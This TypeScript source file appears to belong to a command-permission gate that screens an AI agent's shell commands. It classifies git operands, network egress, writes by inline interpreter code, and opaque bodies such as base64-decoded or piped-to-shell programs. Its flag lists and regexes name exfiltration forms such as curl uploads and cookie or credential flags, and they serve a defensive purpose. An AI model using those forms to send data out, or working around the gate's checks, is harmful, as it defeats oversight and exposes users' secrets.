 * patch read, auto-allowed (2026-11-13 probe; and the 11-10 ledger row where
 * the judge reported `/tmp/halter-mac.patch` as a floor blind spot was this
 * gap, not judge noise).
 *
 * `args` is git's argument list — everything AFTER the `git` word, so the
 * returned indices address that list directly.
 */
export function gitOperandRoles(args: string[]): GitOperandRoles | null {
  let i = 0;
  let repoIdx = -1;
  while (i < args.length) {
    const a = stripQuotes(args[i]);
    const eq = a.startsWith("--") ? a.indexOf("=") : -1;
    const name = eq > 0 ? a.slice(0, eq) : a;
    if (GIT_REPO_FLAGS.has(name)) {
      repoIdx = eq > 0 ? i : i + 1;
      i += eq > 0 ? 1 : 2;
      continue;
    }
    // `-C DIR` may also be spelled glued (`git -C/tmp status`): the directory
    // lives inside the flag token, so the walk has to consume it here or the
    // subcommand becomes unreadable and nothing is minted.
    if (name === "-C" || (name.startsWith("-C") && !name.startsWith("--") && name.length > 2)) {
      repoIdx = i;
      i += 1;
      continue;
    }
    // `-c KEY=VAL` consumes a value; a bare `--flag=x` does not. Any other
    // leading dash ends the global-flag walk (the subcommand is then unreadable,
    // and only an explicit `-C DIR` still gets minted).
    if (a === "-c") i += 2;
    else if (GIT_GLOBAL_FLAGS.has(a) || (a.startsWith("--") && a.includes("="))) i += 1;
    else break;
  }
  if (i >= args.length) return repoIdx >= 0 ? { sub: "", repoIdx, writesRepo: false, reads: [], writes: [] } : null;
  const sub = stripQuotes(args[i]).toLowerCase();
  const rest = args.slice(i + 1);
  const reads: number[] = [];
  const writes: number[] = [];
  if (GIT_PATCH_OPERAND_SUBCOMMANDS.has(sub)) {
    // apply/am take their patch / mailbox as a positional; every option of
    // theirs carries its value inline (`-p2`, `--directory=DIR`, `--whitespace=fix`).
    for (let j = 0; j < rest.length; j++) {
      const a = stripQuotes(rest[j]);
      if (a === "--") break;
      if (a.startsWith("-")) continue;
      reads.push(i + 1 + j);
    }
  } else if (GIT_WRITE_OPERAND_SUBCOMMANDS.has(sub)) {
    // `git init DIR` writes DIR (its `.git`); with no operand it writes the
    // folder it runs in, which is `writesRepo`'s base-write job.
    for (let j = 0; j < rest.length; j++) {
      const a = stripQuotes(rest[j]);
      if (a === "--") break;
      if (a.startsWith("-")) continue;
      writes.push(i + 1 + j);
    }
  } else if (sub === "clone") {
    // `git clone SRC [DIR]`: SRC is a read (a plain clone of a tree on disk),
    // DIR is the folder it lays down. With no DIR the new folder lands inside
    // the folder the command runs in — the base's job, so nothing is minted.
    let pos = 0;
    for (let j = 0; j < rest.length; j++) {
      const a = stripQuotes(rest[j]);
      if (a === "--") break;
      if (a.startsWith("-")) continue;
      if (pos === 0 && !GIT_REMOTE_SOURCE_RE.test(a)) reads.push(i + 1 + j);
      else if (pos === 1) writes.push(i + 1 + j);
      pos++;
    }
  } else {
    const flags = GIT_FILE_READ_FLAGS[sub];
    if (flags) {
      for (let j = 0; j < rest.length; j++) {
        const a = stripQuotes(rest[j]);
        const eq = a.startsWith("--") ? a.indexOf("=") : -1;
        const name = eq > 0 ? a.slice(0, eq) : a;
        if (flags.includes(name)) {
          if (eq > 0) reads.push(i + 1 + j);
          else if (rest[j + 1] !== undefined) { reads.push(i + 2 + j); j++; }
        } else if (/^-F\S/.test(a)) {
          reads.push(i + 1 + j); // the glued `-Fmsg.txt` spelling
        }
      }
    }
  }
  return {
    sub,
    repoIdx,
    writesRepo: gitSubcommandWritesRepo(sub, rest),
    reads,
    writes,
  };
}

/** git subcommands that talk to a remote. */
export const GIT_NETWORK_SUBCOMMANDS = new Set(["push", "fetch", "pull", "clone", "ls-remote"]);

/**
 * The git half of the D-a fetch set: inbound only, nothing local leaves.
 * `clone` is deliberately NOT here — it lays down a whole tree, so it stays on
 * the absolute side with `push`; the folder it lays down is a location the floor
 * sees as well (`gitOperandRoles` mints its destination operand as a write).
 */
export const GIT_FETCH_SUBCOMMANDS = new Set(["fetch", "pull", "ls-remote"]);

/**
 * curl/wget flags whose operand is data the command SENDS OUT: a request body,
 * a form, a file upload, a credential, a cookie. Their presence makes the
 * command an upload (D-a: the exfil half — whether what leaves is secret is not
 * verifiable from the text, so intent cannot stand in for the user's call).
 * Short forms may carry the value attached (`-d'x=1'`, `-Tf`), which the caller
 * matches on the two-character prefix.
 */
export const UPLOAD_BODY_FLAGS = new Set([
  "-d", "--data", "--data-ascii", "--data-binary", "--data-raw", "--data-urlencode",
  "--json",
  "-F", "--form", "--form-string", "-T", "--upload-file",
  "-b", "--cookie", "-u", "--user", "--proxy-user",
  "-K", "--config", "--netrc", "--netrc-file", "--oauth2-bearer", "--aws-sigv4",
  "--post-data", "--post-file", "--body-data", "--body-file", // wget
  "--password", "--http-user", "--http-password", // wget auth
]);

/** The HTTP method switch: its VALUE decides inbound vs outbound (`-X GET` is a
 *  fetch, `-X POST`/`PUT`/`PATCH`/`DELETE` mutate remote state — not fetch). */
export const HTTP_METHOD_FLAGS = new Set(["-X", "--request", "--method"]);

/** Copy-to-remote commands. Direction is NOT parsed: an scp/rsync operand can
 *  be inbound (`scp host:f ./`) or outbound (`scp ./f host:`), and a bug in that
 *  parse would move an upload into the judged half, so the whole family stays
 *  on the absolute side (known friction, docs/dspa-intent-floor.md §9). */
export const UPLOAD_COPY_COMMANDS = new Set(["scp", "sftp", "ftp", "rsync"]);

/** http(s) URL in command text (non-global). The bracket alternative keeps a
 *  bracketed IPv6 host whole (`http://[::1]:9931/x`): the plain class used to
 *  stop at `]`, so the host reached the loopback check truncated. */
export const NETWORK_URL_RE = /https?:\/\/(?:\[[0-9A-Fa-f:.]+\]|[^\s"'`)\]])+/;

export const NETWORK_URL_RE_GLOBAL = new RegExp(NETWORK_URL_RE.source, "g");

/** cargo subcommands that fetch from the crates registry. */
const CARGO_FETCH_SUBS = new Set(["fetch", "add", "update", "vendor"]);

/** go forms that fetch from the module proxy (`get`, `install`, and the
 *  `mod` two-word forms `download`/`tidy`). */
const GO_FETCH_FORMS = new Set(["get", "install", "mod download", "mod tidy"]);

/**
 * Explicit go/cargo fetch forms — the D8 fetch class (registry fetch +
 *  build-script execution) the floor stops for npm/pip. go/cargo THEMSELVES
 *  stay D1-judgeable dangerous commands (`cargo build` is pinned judgeable)
 *  — only the explicit fetch forms hit the egress floor. Quote-aware like
 *  gitNetworkSubcommand; go's `-C` consumes a value argument.
 */
export function goCargoFetchForm(words: string[]): string | null {
  const start = skipEnvPrefixes(words);
  const first = stripQuotes(words[start])?.toLowerCase();
  if (first !== "cargo" && first !== "go") return null;
  const sub: string[] = [];
  let i = start + 1;
  while (i < words.length && sub.length < 2) {
    const w = stripQuotes(words[i]);
    if (w.startsWith("-")) {
      if (w === "-C") i++; // -C dir consumes its value
      i++;
      continue;
    }
    sub.push(w.toLowerCase());
    i++;
  }
  if (first === "cargo") {
    return sub[0] && CARGO_FETCH_SUBS.has(sub[0]) ? `cargo ${sub[0]}` : null;
  }
  for (const n of [2, 1]) {
    const form = sub.slice(0, n).join(" ");
    if (GO_FETCH_FORMS.has(form)) return `go ${form}`;
  }
  return null;
}

/**
 * All network egress in a command: per-segment OPERATIVE first words that can
 * open a network (or fetch/deploy — see NETWORK_COMMANDS), `git` remote
 * subcommands (resolved past global flags), and http(s) URLs anywhere in the
 * text (deduped, in order).
 *
 * Shared with the /dspa hard gate (dspa-gate.ts networkHit — first hit),
 * which layers one exception on top: package-manager RUN forms (D8) are
 * judgeable there, though still annotated here. The operative-command and
 * git-subcommand resolution lives in the shared helpers above so the two
 * cannot drift: a command the gate treats as network egress must not be
 * annotated "network: none" in the packet the judge sees.
 */
export function findNetworkEgress(
  command: string,
  segments: string[],
): { commands: string[]; urls: string[] } {
  const commands: string[] = [];
  const add = (hit: string) => {
    if (!commands.includes(hit)) commands.push(hit);
  };
  for (const seg of segments) {
    const words = seg.trim().split(/\s+/);
    // stripQuotes: a quoted command word ("ssh" host) is the same egress to
    // the shell — the first word is judged dequoted (git subcommand
    // resolution is quote-aware in gitNetworkSubcommand).
    const first = stripQuotes(words[skipEnvPrefixes(words)])?.toLowerCase();
    if (!first) continue;
    if (NETWORK_COMMANDS.has(first)) {
      add(first);
      continue;
    }
    const sub = gitNetworkSubcommand(words);
    if (sub) add(`git ${sub}`);
    const gc = goCargoFetchForm(words);
    if (gc) add(gc);
  }
  const urls: string[] = [];
  for (const m of command.matchAll(NETWORK_URL_RE_GLOBAL)) {
    if (!urls.includes(m[0])) urls.push(m[0]);
  }
  return { commands, urls };
}

/** Pre-compiled regex for tee write check. */
const TEE_WRITE_RE = /\btee\b.*\S/;

/** Pre-compiled regex for sort -o / --output write target (space, `=`, attached
 *  -ox, and cluster -ro forms — getopt lets -o consume the rest of the token
 *  or the next token). */
export const SORT_OUTPUT_RE = /(?:^|\s)(?:--output(?:\s+|=)\S+|-[a-zA-Z]*o(?:\S+|\s+\S+))/;

/** Commands that always perform write operations (unconditional — no flag-dependent behavior). */
const ALWAYS_WRITE = new Set([
  "rm", "rmdir", "unlink", "mv", "cp", "chmod", "chown",
  "touch", "mkdir", "dd", "truncate", "patch", "install", "ln",
]);

/** Archive/package-manager commands that always write. */
const ALWAYS_WRITE_ARCHIVE_PKG = new Set([
  "tar", "zip", "unzip", "gzip", "gunzip",
  "pip", "npm", "yarn", "cargo", "go", "uv",
  // npx executes (and can fetch) arbitrary packages — wrapper delegation
  // (timeout npx …) must not treat it as benign.
  "npx",
]);

// ── Inline-code write evidence ───────────────────────────────────────────
//
// An interpreter used to be write-capable BY SHAPE: a `-c`/`-e` flag or a
// heredoc was enough. The 2026-10-16 ledger is what that costs — 8 of 74
// prompts said `write outside base` for commands that read
// (`cd ~/x && python3 -c "json.load(open('f.json'))"` under a re-based cwd),
// and the Always-Allow tier of those prompts stored a session WRITE grant for
// a read. Body evidence decides now: inspected code with no write primitive
// touches the base it runs in, it does not write it. The one direction that
// stays fail-closed is the body we cannot read — a program that arrives from
// a variable or a command substitution, a heredoc the shell expands, a
// decoded blob, or a body the caller never hands us.

/** One code body a segment hands to an interpreter, as the parser saw it. */
export interface CodeBody {
  text: string;
  /** True when the text is not what the interpreter ran: the shell expanded
   * part of it (`$f`, `$( )`, an unquoted heredoc), or it came from a
   * variable. An opaque body is write-capable — no argument about it. */
  opaque: boolean;
}

/** Write primitives in code (python / node / perl / ruby / php / shell-in-code). */
const CODE_WRITE_RES: RegExp[] = [
  // open(path, "w") / .open(p, "a") / mode="w+" — a bare open(path) is a read,
  // so the mode must be its own argument (`[^)]*` would match the path).
  /\bopen\s*\([\s\S]{0,200}?,\s*['"][rwaebxtn+]{1,4}['"]\s*[,)]/,
  /\bmode\s*=\s*['"][^'"\s]{1,6}[wa+]/,
  // handle / pathlib / node-fs writes.
  /\.(?:write_text|write_bytes|writelines|writeFileSync|appendFileSync|writeFile|appendFile)\s*\(/,
  /\b(?:write|append)File(?:Sync)?\s*\(/,
  /\.(?:touch|unlink|rmdir|mkdir|makedirs|rename)\s*\(/,
  // module-level filesystem mutations.
  /\b(?:os|shutil)\s*\.\s*(?:remove|rmdir|removedirs|renames?|replace|truncate|unlink|makedirs?|mkdir|move|copytree|copyfile|copy2?|chown|chmod|link|symlink|startfile|execl?p?[ec]?[vl]*|spawn[lv]\w*)\s*\(/,
  /\bfs(?:Promises)?\s*\.\s*(?:writeFile|appendFile|unlink|rm|mkdir|rmdir|rename|copyFile|cp|truncate|chmod|chown|symlink|link)\w*\s*\(/,
  /\b(?:unlinkSync|rmSync|mkdirSync|rmdirSync|renameSync|truncateSync|copyFileSync|cpSync|rimraf)\s*\(/,
  // code that runs a program: what that program does is not in this text.
  /\b(?:os\.system|os\.popen|subprocess|execSync|spawnSync|execFileSync|child_process|shell\s*=\s*True)\b/,
  // ruby / php write and exec primitives.
  /\b(?:FileUtils|Pathname)\s*\.\s*(?:mv|rm|rm_rf|cp|copy|remove)\b|\bFile\.(?:delete|write|open|rename|unlink|touch|mkdir)\b|\bIO\.write\b/,
  /\b(?:file_put_contents|fwrite|fputs|passthru|shell_exec|proc_open|popen|mkdir|rmdir|touch|rename|unlink|chmod|chown|copy)\s*\(/,
  // a shell command inside a string, in the verbs that create or change files.
  /(?:^|[\s;'"`])(?:rm|mv|cp|dd|tee|install|truncate|touch|chmod|chown|chgrp|ln|mkdir|rmdir|rename|unlink|patch)\s+[-'"$\w]/,
  // a mode string passed as an argument: perl `open(my $f, '>', $p)`, C-style
  // fopen. Python's open(f,'w') is caught above; a bare '>' only appears here.
  /,\s*['"][+<>]{1,2}r?['"]\s*[,)]/,
  /\bsed\s+(?:-[a-zA-Z]*[iI]\b|--in-place)/,
  /\bdd\s+if=/,
  // a redirect to something path-shaped (`x > 5` and `-> "T"` are not one).
  /(?:^|[\s;'"`])>{1,2}\s*['"]?(?=[./~$]|\w+[./])[\w./~$-]+/,
  // the body assembles more code.
  /\b(?:eval|exec)\s*\(/,
];

/** Body text that means we are not reading what runs: a substitution the shell
 * performed, a command substitution, a decoded blob, a pipe into a program. */
const OPAQUE_CODE_BODY_RE = /\$\(|`|\|\s*(?:sh|bash|zsh|dash|ksh|python\d*|node|perl|ruby|php)\b|base64\s+(?:-d|--decode)/;

/**
 * Calls a code body makes that DO NOT write their path arguments, by leaf name
 * (`os.path.exists`, `fs.readFileSync`, `print` — the receiver is irrelevant).
 * This list is the ONLY thing that takes a body-named path off the write bar,
 * so every entry must be a call that cannot create, truncate, move or delete
 * anything: existence, metadata, listing, reading, or printing a value. A name
 * missing here (and from BODY_FLOW_CALLS / the source side of
 * BODY_COPY_CALLS) costs a prompt, never a missed write.
 */
export const BODY_READ_CALLS: ReadonlySet<string> = new Set([
  // python os / os.path / pathlib: existence and metadata
  "exists", "lexists", "isdir", "isfile", "islink", "isabs", "ismount", "samefile", "sameopenfile",
  "stat", "lstat", "getsize", "getmtime", "getatime", "getctime", "access", "readlink",
  // python: reading content
  "listdir", "scandir", "walk", "read", "read_text", "read_bytes", "readline", "readlines",
  "glob", "iglob", "rglob", "fnmatch", "match", "full_match",
  // node fs: existence, metadata, reading
  "existsSync", "readFileSync", "readFile", "readdirSync", "readdir", "lstatSync",
  "realpathSync", "opendirSync", "createReadStream", "readlinkSync",
  // fs-innocuous value calls: a path printed or logged is a path read.
  "print", "printf", "log", "warn", "error", "info", "debug", "repr", "str", "format", "len",
  "inspect", "stringify", "includes", "indexOf", "startsWith", "endsWith", "test",
]);

/**
 * PURE path algebra: takes a path, returns a path, touches nothing. A literal
 * inside one is neither read nor written HERE — the value continues, so the
 * verdict moves to wherever the result lands (analysis/body-roles.ts).
 */
export const BODY_FLOW_CALLS: ReadonlySet<string> = new Set([
  "join", "split", "splitext", "dirname", "basename", "abspath", "realpath", "relpath",
  "normpath", "normcase", "commonpath", "commonprefix", "expanduser", "expandvars",
  "resolve", "absolute", "as_posix", "strip", "removesuffix", "removeprefix",
]);

/**
 * copy-style calls: argument 1 is the SOURCE (a read), every later argument is
 * a destination (a write). Move/rename/replace are NOT here: a move writes its
 * source too (it removes it), so both of their arguments stay writes.
 */
export const BODY_COPY_CALLS: ReadonlySet<string> = new Set([
  "copy", "copy2", "copyfile", "copytree", "copyFileSync", "copyFile", "copySync", "cp", "cpSync",
]);

/** An in-place flag on the invocation itself (`perl -pi -e`, `ruby -i`, the sed
 * form) writes its operand whatever the program body says. */
const IN_PLACE_FLAG_RE = /(?:^|\s)-[a-zA-Z]*i[a-zA-Z]*(?=\s)/;

/** Pseudo-device sinks inside a shell body (`2>/dev/null`, `>/dev/stderr`). */
const SHELL_BODY_DEV_SINK_RE = /^\/dev\/(?:null|stderr|stdout)$/;

/** An output redirect inside a shell body (`sh -c 'echo x > f'`) is invisible
 * to the outer-command redirect scan (and `sh -c` bodies mint no paths into the
 * path set), so EVERY file redirect — relative, absolute, tilde, or expanded —
 * counts as write-capable. Only fd duplications (`2>&1`, `>&-`) and standard
 * `/dev/{null,stderr,stdout}` sinks are non-writes. */
function shellBodyRedirect(body: string): boolean {
  const re = /(?:\d*>>?|&>)/g;
  let m: RegExpExecArray | null;
  while ((m = re.exec(body))) {
    const rest = body.slice(m.index + m[0].length).trimStart();
    // `&` stays part of the token: `>&2` / `>&-` are fd operations, not writes.
    const tok = (rest.match(/^[^\s'"`;|()]+/) ?? [""])[0];
    if (!tok) return true;
    if (tok.startsWith("&") || /^\d+$/.test(tok)) continue;
    if (SHELL_BODY_DEV_SINK_RE.test(tok)) continue;
    return true;
  }
  return false;
}

/**
 * The stages of a shell body (`sh -c 'sleep 5; sh job.sh'`), with the
 * redirects whose target is absolute/home dropped so the split leaves no
 * stray token. TWO consumers, one parser: the write-verb scan below and the
 * inline-body hand-off scan (config/script-operand.ts) — two parsers of one
 * body is how a body stops being evidence for one of them (the G4/G6 lesson).
 * A relative-target redirect is KEPT: for the write scan it is the write.
 */
export function shellBodyStages(body: string): string[] {
  return body
    .replace(/(?:\d*>>?|&>|<)+\s*(?:&[\d-]+|(?:~|\/)[^\s'"`;|)]*)/g, " ")
    .split(/[;\n|&]+/)
    .map((s) => s.trim())
    .filter(Boolean);
}

/** A shell body (`sh -c '…'`) is a list of shell commands, so its write-ness
 * is decided by the verbs it runs. The write-verb check runs before the set
 * check because `isAllowedCommand` is the auto-allow TABLE, not a read set —
 * `touch` is on it, and so is every entry whose allowance depends on segment-
 * level vetting (`git`, `grep`, `sort`, `timeout`). A body stage never gets
 * that vetting — it runs inside someone else's segment — so only the
 * unconditionally-safe subset (table entries with no exclusion reason) counts
 * as safe here. A stage with no model at all is assumed to write.
 * A python body has no such verb set — its write-ness comes from CODE_WRITE_RES. */
function shellBodyWrites(body: string): boolean {
  if (shellBodyRedirect(body)) return true;
  // Only fd operations and absolute-target redirects reach here (everything
  // else was a write above), and shellBodyStages drops them so the verb scan
  // sees real stages — splitting on `&` would otherwise leave a stray `2`.
  const stages = shellBodyStages(body);
  if (stages.length === 0) return false;
  for (const st of stages) {
    const raw = st.replace(/^['"`]+/, "").split(/[\s'"`]+/)[0].toLowerCase();
    if (!raw) return true;
    const verb = raw.includes("/") ? raw.slice(raw.lastIndexOf("/") + 1) : raw;
    if (isWriteOperation(verb, st)) return true;
    if (!unconditionallySafeCommands.has(verb)) return true;
  }
  return false;
}

/**
 * Does the code a segment hands to an interpreter write anything the shell
 * would not have written by itself?
 * @param bodies  the bodies the parser saw; an empty list means the caller
 *                knows the segment has inline code but has no text for it —
 *                not inspectable, so write-capable.
 * @param shell   the verb is a shell (`sh -c`), so decide by stage verbs.
 */
export function codeBodiesWrite(bodies: CodeBody[], shell = false): boolean {
  if (bodies.length === 0) return true;
  for (const b of bodies) {
    if (b.opaque || OPAQUE_CODE_BODY_RE.test(b.text)) return true;
    if (shell ? shellBodyWrites(b.text) : CODE_WRITE_RES.some((re) => re.test(b.text))) return true;
  }
  return false;
}

/**
 * Is this body text something we are not reading (see OPAQUE_CODE_BODY_RE)?
 * Callers that hold raw text, not a CodeBody record, ask this: an opaque body
 * keeps every path it names as a write, because what runs is not in the text.
 */
export function codeBodyOpaque(text: string): boolean {
  return OPAQUE_CODE_BODY_RE.test(text);
}

/**
 * Text-only form, for callers that have segment text and no body records
 * (`isWriteOperation`). Only an inline program the text itself carries is
 * inspectable: a script FILE's content was never handed over (`bash script.sh`
 * is opaque code), and a heredoc body does not appear in segment text at all.
 */
export function codeWriteCapable(command: string, text: string): boolean {
  if (IN_PLACE_FLAG_RE.test(text)) return true;
  const inline = text.match(/(?:^|\s)-[ce]\s+(["'])([\s\S]*?)\1/);
  if (!inline) return true; // no program text in hand
  const body = inline[2];
  if (OPAQUE_CODE_BODY_RE.test(body)) return true;
  return SHELL_INTERPRETERS.has(command) ? shellBodyWrites(body) : CODE_WRITE_RES.some((re) => re.test(body));
}

// ── Write operation handlers ──

/** Command → write check (match, evaluate). */
const WRITE_HANDLERS: Array<{ match: (cmd: string) => boolean; evaluate: (cmd: string, context: string) => boolean }> = [
  { match: (c) => ALWAYS_WRITE.has(c), evaluate: () => true },
  { match: (c) => ALWAYS_WRITE_ARCHIVE_PKG.has(c), evaluate: () => true },
  { match: (c) => c === "sed", evaluate: (_, ctx) => dangerousSedFlags.test(ctx) },
  // awk rewrites its operands only by flag; its PROGRAM-side writes (`print > F`,
  // `getline < F`) name no operand at all and are the risk layer's job
  // (analysis/evaluators/tool-evaluator).
  { match: (c) => awkVariants.has(c), evaluate: (_, ctx) => dangerousAwkFlags.test(ctx) },
  { match: (c) => c === "tee", evaluate: (_, ctx) => TEE_WRITE_RE.test(ctx) },
  { match: (c) => c === "sort", evaluate: (_, ctx) => SORT_OUTPUT_RE.test(ctx) },
  // An interpreter is write-capable on the evidence of its code, not on the
  // shape of the call (see the body-evidence block above).
  { match: (c) => SHELL_INTERPRETERS.has(c), evaluate: (cmd, ctx) => codeWriteCapable(cmd, ctx) },
  { match: (c) => SCRIPT_INTERPRETERS.has(c), evaluate: (cmd, ctx) => codeWriteCapable(cmd, ctx) },
];

/**
 * Check whether a given command + surrounding context is a write operation.
 * Consolidates the duplicated logic from isWrapperRunningWrite and isFindExecWrite.
 *
 * @param command  The command name to check (lowercase).
 * @param context  The full segment text after the command (for flag-dependent checks like sed -i).
 */
export function isWriteOperation(command: string, context: string): boolean {
  for (const handler of WRITE_HANDLERS) {
    if (handler.match(command)) return handler.evaluate(command, context);
  }
  return false;
}
